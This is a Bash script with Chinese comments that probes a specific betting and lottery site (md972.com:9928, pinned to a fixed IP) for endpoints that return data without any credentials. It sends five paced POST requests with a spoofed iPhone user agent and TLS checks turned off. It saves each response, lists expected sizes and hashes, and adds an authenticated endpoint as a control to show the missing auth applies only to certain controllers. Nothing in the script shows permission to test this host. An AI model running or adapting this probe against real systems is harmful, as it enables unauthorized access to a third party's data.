#!/usr/bin/env bash
# /actForPhone bd / pls / worldcup 三组子控制器「零凭据可读」判定脚本（5 发，串行 >=3.2s）
# 前置：零账号 / 零 token / 零 Cookie；必须 --noproxy '*' 直连并保持 SNI
# 用法：改 B / R / UA 后 bash 本脚本；逐发保存 body 便于比对体积与 md5

B='https://md972.com:9928'
R='--resolve md972.com:9928:20.189.122.89'
UA='Mozilla/5.0 (iPhone; CPU iPhone OS 16_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6 Mobile/15E148 Safari/604.1'

hit(){ # $1=label $2=path $3=data
  echo "===== $1  POST $2"
  curl -sk --noproxy '*' $R -A "$UA" -X POST "$B$2" \
       -H 'Content-Type: application/x-www-form-urlencoded' \
       --data "$3" \
       -o "body_$1.bin" \
       -w 'HTTP=%{http_code}  SIZE=%{size_download}B  MD5=%{md5_expected}\n'
  head -c 400 "body_$1.bin"; echo; echo
  sleep 3.2
}

# ① bd 命名空间：真实赛事列表 + 赔率
#   期望 200 / 18198B / md5 efee0a455f15
#   {"status":"_0000","message":"OK","list":[{"bout_index":"302611443","stop_sale_time":"2026-11-11 10:55:00",
#    "sp":"[[0],[0],[0],[0],[0],[2.03,1.96]]","concede_gg":"5.5","home_team":"...","away_team":"..."}]}
hit bd_getMatchList /actForPhone/bd/getMatchList \
  'action=ajaxMatchInfoForPhone&type=bjdc&version=36&channel=h5&source=web'

# ② pls 命名空间：彩票走势全字段（B0-B9 / S0-S9 / G0-G6）
#   期望 200 / 11295B / md5 b8d9afd2076c
#   [{"id":558,"bout_index":"2022-239","lottery_number":"2,8,9","zst_id":"842","B0":14,...,"G6":8}]
hit pls_plslist /actForPhone/pls/plslist \
  'version=36&channel=h5&source=web'

# ③ pls 命名空间：期次信息
#   期望 200 / 95B / {"status":"_0000","message":"OK","list":{"bout_index":26301,"stop_time":"..."}}
hit pls_plsinfo /actForPhone/pls/plsinfo 'type=ssq'

# ④ worldcup 命名空间：世界杯玩法
#   期望 200 / 77B / {"status":"_0000","message":"OK","list":[],"stop_time":"2026-07-19 23:00:00"}
hit worldcup_championlist /actForPhone/worldcup/championlist ''

# ⑤ 【必做对照】同宿主正常鉴权门：证明不是整站无鉴权，而是子控制器级分叉
#   期望 200 / 63B / md5 87a475cd05a5 / {"status":"_4001","message":"请求非法,没有用户信息!"}
hit ctrl_rank_list /actForPhone/rank/list \
  'page=1&version=36&channel=h5&source=web'